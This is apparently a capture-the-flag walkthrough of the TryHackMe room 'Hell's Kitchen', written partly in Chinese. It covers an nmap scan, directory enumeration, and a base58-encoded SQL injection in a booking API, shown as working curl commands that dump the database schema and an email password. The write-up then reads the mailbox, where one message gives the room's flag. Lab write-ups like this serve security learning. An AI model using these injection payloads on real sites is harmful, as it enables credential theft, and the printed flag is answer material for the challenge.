---
date: 2025-02-18T17:51:56+08:00
title : 'TryHackMe-DX2: Hell''s Kitchen'
categories:
  - Target Machine
tags:
  - tryhackme
---

```text
$ nmap -sVC -O 10.10.132.182 -p 80,4346 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-18 04:54 EST
Nmap scan report for 10.10.132.182
Host is up (0.33s latency).

PORT     STATE SERVICE VERSION
80/tcp   open  http
|_http-title: Welcome to the 'Ton!
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.0 200 OK
|     content-length: 859
|     date: Tue, 18 Feb 2025 09:55:04 GMT
|     <!DOCTYPE html>
|     <html>
|     <head>
|     <meta charset="utf-8">
|     <title>Welcome to the 'Ton!</title>
|     <link rel="stylesheet" href="static/style.css"></link>
|     </head>
|     <body>
|     <div class="main">
|     <img src="static/hotel-logo.webp" alt="The 'Ton Hotel" />
|     <h1>Welcome to the 'Ton!</h1>
|     <h2>Fine Hotel Rooms, Hell's Kitchen, New York</h2>
|     <button id="booking" disabled>Book your Room</button>
|     <button onclick="window.location.href='/guest-book'">Guest Book</button>
|     <button onclick="window.location.href='/about-us'">About Us</button>
|     <img src="static/TonOutside.webp" alt="View from the Street" width="800px" />
|     </div>
|     <div class="footer">Copyright @ 2052</div>
|     <script src="static/check-roo
|   HTTPOptions:
|     HTTP/1.0 404 Not Found
|     content-length: 0
|     date: Tue, 18 Feb 2025 09:55:05 GMT
|   NULL:
|     HTTP/1.1 408 Request Timeout
|     content-length: 0
|     connection: close
|     date: Tue, 18 Feb 2025 09:55:03 GMT
|   RTSPRequest:
|     HTTP/1.1 400 Bad Request
|     content-length: 0
|     connection: close
|_    date: Tue, 18 Feb 2025 09:55:08 GMT
4346/tcp open  elanlm?
| fingerprint-strings:
|   GenericLines:
|     HTTP/1.1 408 Request Timeout
|     content-length: 0
|     connection: close
|     date: Tue, 18 Feb 2025 09:55:08 GMT
|   GetRequest:
|     HTTP/1.0 200 OK
|     content-length: 10909
|     date: Tue, 18 Feb 2025 09:55:09 GMT
|     <!DOCTYPE html>
|     <html>
|     <head>
|     <title>NYCCOM.USERS.PUB</title>
|     <style>
|     html, body {
|     height: 100%;
|     background-color: black;
|     color: white;
|     font-family: 'Courier New', Courier, monospace;
|     font-size: 1em;
|     body {
|     margin: 0;
|     display: flex;
|     align-items: center;
|     justify-content: center;
|     .background {
|     width: 28em;
|     height: 7em;
|     background-color: #777;
|     position: absolute;
|     border-radius: 1em;
|     border: 0.2em solid #999;
|     clip-path: polygon(75% 0, 100% 100%, 100% 100%, 0 100%, 0 0);
|   NULL:
|     HTTP/1.1 408 Request Timeout
|     content-length: 0
|     connection: close
|_    date: Tue, 18 Feb 2025 09:55:03 GMT
2 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port80-TCP:V=7.95%I=7%D=2/18%Time=67B458F8%P=x86_64-pc-linux-gnu%r(NULL
SF:,6B,"HTTP/1\.1\x20408\x20Request\x20Timeout\r\ncontent-length:\x200\r\n
SF:connection:\x20close\r\ndate:\x20Tue,\x2018\x20Feb\x202025\x2009:55:03\
SF:x20GMT\r\n\r\n")%r(GetRequest,3A8,"HTTP/1\.0\x20200\x20OK\r\ncontent-le
SF:ngth:\x20859\r\ndate:\x20Tue,\x2018\x20Feb\x202025\x2009:55:04\x20GMT\r
SF:\n\r\n<!DOCTYPE\x20html>\n<html>\n\x20\x20\x20\x20<head>\n\x20\x20\x20\
SF:x20\x20\x20\x20\x20<meta\x20charset=\"utf-8\">\n\x20\x20\x20\x20\x20\x2
SF:0\x20\x20<title>Welcome\x20to\x20the\x20'Ton!</title>\n\x20\x20\x20\x20
SF:\x20\x20\x20\x20<link\x20rel=\"stylesheet\"\x20href=\"static/style\.css
SF:\"></link>\n\x20\x20\x20\x20</head>\n\x20\x20\x20\x20<body>\n\x20\x20\x
SF:20\x20\x20\x20\x20\x20<div\x20class=\"main\">\n\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20\x20\x20\x20<img\x20src=\"static/hotel-logo\.webp\"\x20alt=
SF:\"The\x20'Ton\x20Hotel\"\x20/>\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20<h1>Welcome\x20to\x20the\x20'Ton!</h1>\n\x20\x20\x20\x20\x20\x
SF:20\x20\x20\x20\x20\x20\x20<h2>Fine\x20Hotel\x20Rooms,\x20Hell's\x20Kitc
SF:hen,\x20New\x20York</h2>\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20<button\x20id=\"booking\"\x20disabled>Book\x20your\x20Room</button>\
SF:n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20<button\x20onclick=\"w
SF:indow\.location\.href='/guest-book'\">Guest\x20Book</button>\n\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20<button\x20onclick=\"window\.loc
SF:ation\.href='/about-us'\">About\x20Us</button>\n\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20<img\x20src=\"static/TonOutside\.webp\"\x20alt
SF:=\"View\x20from\x20the\x20Street\"\x20width=\"800px\"\x20/>\n\x20\x20\x
SF:20\x20\x20\x20\x20\x20</div>\n\x20\x20\x20\x20\x20\x20\x20\x20<div\x20c
SF:lass=\"footer\">Copyright\x20@\x202052</div>\n\x20\x20\x20\x20\x20\x20\
SF:x20\x20<script\x20src=\"static/check-roo")%r(HTTPOptions,52,"HTTP/1\.0\
SF:x20404\x20Not\x20Found\r\ncontent-length:\x200\r\ndate:\x20Tue,\x2018\x
SF:20Feb\x202025\x2009:55:05\x20GMT\r\n\r\n")%r(RTSPRequest,67,"HTTP/1\.1\
SF:x20400\x20Bad\x20Request\r\ncontent-length:\x200\r\nconnection:\x20clos
SF:e\r\ndate:\x20Tue,\x2018\x20Feb\x202025\x2009:55:08\x20GMT\r\n\r\n");
==============NEXT SERVICE FINGERPRINT (SUBMIT INDIVIDUALLY)==============
SF-Port4346-TCP:V=7.95%I=7%D=2/18%Time=67B458F8%P=x86_64-pc-linux-gnu%r(NU
SF:LL,6B,"HTTP/1\.1\x20408\x20Request\x20Timeout\r\ncontent-length:\x200\r
SF:\nconnection:\x20close\r\ndate:\x20Tue,\x2018\x20Feb\x202025\x2009:55:0
SF:3\x20GMT\r\n\r\n")%r(GenericLines,6B,"HTTP/1\.1\x20408\x20Request\x20Ti
SF:meout\r\ncontent-length:\x200\r\nconnection:\x20close\r\ndate:\x20Tue,\
SF:x2018\x20Feb\x202025\x2009:55:08\x20GMT\r\n\r\n")%r(GetRequest,1DE8,"HT
SF:TP/1\.0\x20200\x20OK\r\ncontent-length:\x2010909\r\ndate:\x20Tue,\x2018
SF:\x20Feb\x202025\x2009:55:09\x20GMT\r\n\r\n<!DOCTYPE\x20html>\n<html>\n\
SF:x20\x20\x20\x20<head>\n\x20\x20\x20\x20\x20\x20\x20\x20<title>NYCCOM\.U
SF:SERS\.PUB</title>\n\x20\x20\x20\x20\x20\x20\x20\x20<style>\n\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20html,\x20body\x20{\n\x20\x20\x20\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20height:\x20100%;\n\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20background
SF:-color:\x20black;\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20color:\x20white;\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20font-family:\x20'Courier\x20New',\x20Courier,\x2
SF:0monospace;\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20font-size:\x201em;\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20}\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20body\x20{\n\x20\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20margin:\x200;
SF:\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20displ
SF:ay:\x20flex;\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20align-items:\x20center;\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20justify-content:\x20center;\n\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20}\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\.background\x20{\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20width:\x2028em;\n\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20height:\x207em;\n\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20background-color:\x20#777;\n
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20positio
SF:n:\x20absolute;\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\x20border-radius:\x201em;\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20border:\x200\.2em\x20solid\x20#999;\n\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20clip-path:\x20
SF:polygon\(75%\x200,\x20100%\x20100%,\x20100%\x20100%,\x200\x20100%,\x200
SF:\x200\);\n\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Linux 4.X|2.6.X|3.X|5.X (97%)
OS CPE: cpe:/o:linux:linux_kernel:4.15 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:5
Aggressive OS guesses: Linux 4.15 (97%), Linux 2.6.32 - 3.13 (91%), Linux 3.10 - 4.11 (91%), Linux 3.2 - 4.14 (91%), Linux 4.15 - 5.19 (91%), Linux 5.0 - 5.14 (91%), Linux 2.6.32 - 3.10 (91%), Linux 5.4 (90%)
No exact OS matches for host (test conditions non-ideal).
```

![截图 1](assets/001.png)

```text
$ feroxbuster -u http://10.10.132.182/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip --random-agent
404      GET        0l        0w        0c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       56l      116w     2115c http://10.10.132.182/guest-book
200      GET       32l      113w     1315c http://10.10.132.182/about-us
200      GET       13l       44w      504c http://10.10.132.182/static/check-rooms.js
200      GET       41l       79w      745c http://10.10.132.182/static/style.css
200      GET       84l      425w    33374c http://10.10.132.182/static/hotel-logo.webp
200      GET      339l     2188w   165296c http://10.10.132.182/static/TonOutside.webp
200      GET       21l       62w      859c http://10.10.132.182/
200      GET       77l      477w    38230c http://10.10.132.182/static/gilbert.webp
200      GET       19l      105w     9085c http://10.10.132.182/static/sandra.webp
```

![截图 2](assets/002.png)

![截图 3](assets/003.png)

```text
$ curl http://10.10.132.182/
<!DOCTYPE html>
<html>
    <head>
        <meta charset="utf-8">
        <title>Welcome to the 'Ton!</title>
        <link rel="stylesheet" href="static/style.css"></link>
    </head>
    <body>
        <div class="main">
            <img src="static/hotel-logo.webp" alt="The 'Ton Hotel" />
            <h1>Welcome to the 'Ton!</h1>
            <h2>Fine Hotel Rooms, Hell's Kitchen, New York</h2>
            <button id="booking" disabled>Book your Room</button>
            <button onclick="window.location.href='/guest-book'">Guest Book</button>
            <button onclick="window.location.href='/about-us'">About Us</button>
            <img src="static/TonOutside.webp" alt="View from the Street" width="800px" />
        </div>
        <div class="footer">Copyright @ 2052</div>
        <script src="static/check-rooms.js"></script>
    </body>
</html>

$ curl http://10.10.132.182/static/check-rooms.js
fetch('/api/rooms-available').then(response => response.text()).then(number => {
    const bookingBtn = document.querySelector("#booking");
    bookingBtn.removeAttribute("disabled");
    if (number < 6) {
        bookingBtn.addEventListener("click", () => {
            window.location.href = "new-booking";
        });
    } else {
        bookingBtn.addEventListener("click", () => {
            alert("Unfortunately the hotel is currently fully booked. Please try again later!")
        });
    }
});

$ curl http://10.10.132.182/new-booking
<!DOCTYPE html>
<html>
    <head>
        <meta charset="utf-8">
        <title>Welcome to the 'Ton!</title>
        <link rel="stylesheet" href="static/style.css"></link>
    </head>
    <body>
        <div class="main">
            <a href="/"><img src="static/hotel-logo.webp" alt="The 'Ton Hotel" /></a>
            <h2>No rooms are presently available - Please check again later!</h2>
            <div style="display:none">
                <form method="POST">
                    <label>Select Available Room:<br/><select id="rooms"></select></label>
                    <div>
                        Price per night: c<span id="price">99</span><br/>
                        <label>Nights: <input type="number" id="nights" min="1" value="1" /></label>
                    </div>
                    <input type="submit" value="Confirm & Pay" />
                </form>
            </div>
        </div>
        <div class="footer">Copyright @ 2052</div>
        <script src="static/new-booking.js"></script>
    </body>
</html>

$ curl http://10.10.132.182/static/new-booking.js
function getCookie(name) {
    const value = `; ${document.cookie}`;
    const parts = value.split(`; ${name}=`);
    if (parts.length === 2) return parts.pop().split(';').shift();
}

fetch('/api/booking-info?booking_key=' + getCookie("BOOKING_KEY")).then(response => response.json()).then(data => {
    document.querySelector("#rooms").value = data.room_num;
    document.querySelector("#nights").value = data.days;
});
```

![截图 4](assets/004.png)

```text
$ echo '55oYpt6n8TAVgZajQh857gF7h' | base58 -d
booking_id:7778894

$ echo "booking_id:7778894' OR 1=1 -- -" | base58
7dFWUofbH1ahJMZVfYpY9uaR5G5YcH9EuN9ingEMouXX
```

![截图 5](assets/005.png)

```text
$ echo -n "booking_id:1' order by 2 -- -" | base58
5UBbpHLSVdeXKovifsoS1Lk2ufp6BDXjkMcegdwS

$ echo -n "booking_id:1' order by 3 -- -" | base58
5UBbpHLSVdeXKovifsoS1Lk2ufp6BDXjkrVpm8U4

$ curl 'http://10.10.132.182/api/booking-info?booking_key=5UBbpHLSVdeXKovifsoS1Lk2ufp6BDXjkMcegdwS'
not found

$ curl 'http://10.10.132.182/api/booking-info?booking_key=5UBbpHLSVdeXKovifsoS1Lk2ufp6BDXjkrVpm8U4'
bad request

$ curl http://10.10.132.182/api/booking-info?booking_key=`echo -n "booking_id:1' UNION SELECT 1,2 -- -" | base58`
{"room_num":"1","days":"2"}

$ curl http://10.10.132.182/api/booking-info?booking_key=`echo -n "booking_id:1' UNION SELECT 1,sqlite_version() -- -" | base58`
{"room_num":"1","days":"3.42.0"}

$ curl http://10.10.132.182/api/booking-info?booking_key=`echo -n "booking_id:1' UNION SELECT 1,sql FROM sqlite_schema -- -" | base58`
{"room_num":"1","days":"CREATE TABLE bookings_temp (booking_id TEXT, room_num TEXT, days TEXT)"}

$ curl http://10.10.132.182/api/booking-info?booking_key=`echo -n "booking_id:1' UNION SELECT 1,group_concat(tbl_name) FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%' -- -" | base58`
{"room_num":"1","days":"email_access,reservations,bookings_temp"}

$ curl http://10.10.132.182/api/booking-info?booking_key=`echo -n "booking_id:1' UNION SELECT 1,sql FROM sqlite_master WHERE type!='meta' AND sql NOT NULL AND name ='email_access' -- -" | base58`
{"room_num":"1","days":"CREATE TABLE email_access (guest_name TEXT, email_username TEXT, email_password TEXT)"}

$ curl http://10.10.132.182/api/booking-info?booking_key=`echo -n "booking_id:1' UNION SELECT group_concat(email_username),group_concat(email_password) FROM email_access -- -" | base58`
{"room_num":"NEVER LOGGED IN,NEVER LOGGED IN,NEVER LOGGED IN,pdenton,NEVER LOGGED IN,NEVER LOGGED IN","days":",,,4321chameleon,,"}
```

得到 pdenton:4321chameleon

![截图 6](assets/006.png)

登陆一下

![截图 7](assets/007.png)

![截图 8](assets/008.png)

```text
https://beautifier.io/
<script type = "text/javascript" >
    let elems = document.querySelectorAll(".email_list .row");
for (var i = 0; i < elems.length; i++) {
    elems[i].addEventListener("click", (e => {
        document.querySelector(".email_list .selected").classList.remove("selected"), e.target.parentElement.classList.add("selected");
        let t = e.target.parentElement.getAttribute("data-id"),
            n = e.target.parentElement.querySelector(".col_from").innerText,
            r = e.target.parentElement.querySelector(".col_subject").innerText;
        document.querySelector("#from_header").innerText = n, document.querySelector("#subj_header").innerText = r, document.querySelector("#email_content").innerText = "", fetch("/api/message?message_id=" + t).then((e => e.text())).then((e => {
            document.querySelector("#email_content").innerText = atob(e)
        }))
    })), document.querySelector(".dialog_controls button").addEventListener("click", (e => {
        e.preventDefault(), window.location.href = "/"
    }))
}
const wsUri = `ws://${location.host}/ws`;
socket = new WebSocket(wsUri);
let tz = Intl.DateTimeFormat().resolvedOptions().timeZone;
socket.onmessage = e => document.querySelector(".time").innerText = e.data, setInterval((() => socket.send(tz)), 1e3);
</script>
```

隐藏了一段 JS

关注这里

```text
fetch("/api/message?message_id=" + t)
```

![截图 9](assets/009.png)

依次访问

```text
http://10.10.132.182:4346/api/message?message_id=1
http://10.10.132.182:4346/api/message?message_id=2
http://10.10.132.182:4346/api/message?message_id=3

$ cat 2.txt| base64 -d
From: SweetCharity//GenericMail.34673.78541
To: Paul Denton//NYCNET.33.34.4346
Subject: Miss You

I left a message on your machine but wanted to follow up.  With both of us
traveling it's hard to get together, isn't it?  I miss you so much.  I'll make
it up to you when I get back.  Oh, wait, your brother's staying with you, isn't
he?  Well, just wait until you're alone.  We'll work things out. Promise.

Kisses.

$ cat 3.txt| base64 -d
From: KVORK, Inc.//NYCNET.89.09.64.53
To: Multiple Recipients
Subject: SPAM: Tired of life?

Hello Friend,

Has life become too impersonal, too tedius, too painful for you?  Then now is
the time to exert control, to make that decision which is ultimately the only
real choice we ever have: the decision to die.

Some may describe this as an act of selfishness, but with the dwindling
reserves of natural resources throughout the world you're actually
contributing to the well-being of all those around you.  A recent bill passed
by the United States Congress even authorizes a one-time payment of c10,000 to
your chosen benefactor upon passing away.

So do yourself, your family, and your friends a favor and visit any one of the
KVORK, Inc. clinics in a neighborhood near you. We'll help you make a
difference - quickly and quietly.

Sincerely,

Derek Schmitt
Director of Development, KVORK, inc.

$ cat 4.txt| base64 -d
From: JReyes//UNATCO.00973.20892
To: Paul Denton//NYCNET.33.34.4346
Subject: Settled in yet?

Hey JC,

Thought I'd help you unload your boxes, but I'm tied down trying to get one of
the medical analyzers working.  Damn thing nearly lasered off one of my fingers!
Catch you later for a beer maybe?

Oh, and here's a flag: thm{adb5b797ee0d01a8c052dbee46fbc065e8c52afd}

Jaime

const wsUri = `ws://${location.host}/ws`;
socket = new WebSocket(wsUri);
let tz = Intl.DateTimeFormat().resolvedOptions().timeZone;
socket.onmessage = e => document.querySelector(".time").innerText = e.data, setInterval((() => socket.send(tz)), 1e3);
```

原页链接（显示文字与地址不同）

```text
http://10.10.132.182/api/booking-info?booking_key=%60echo
```
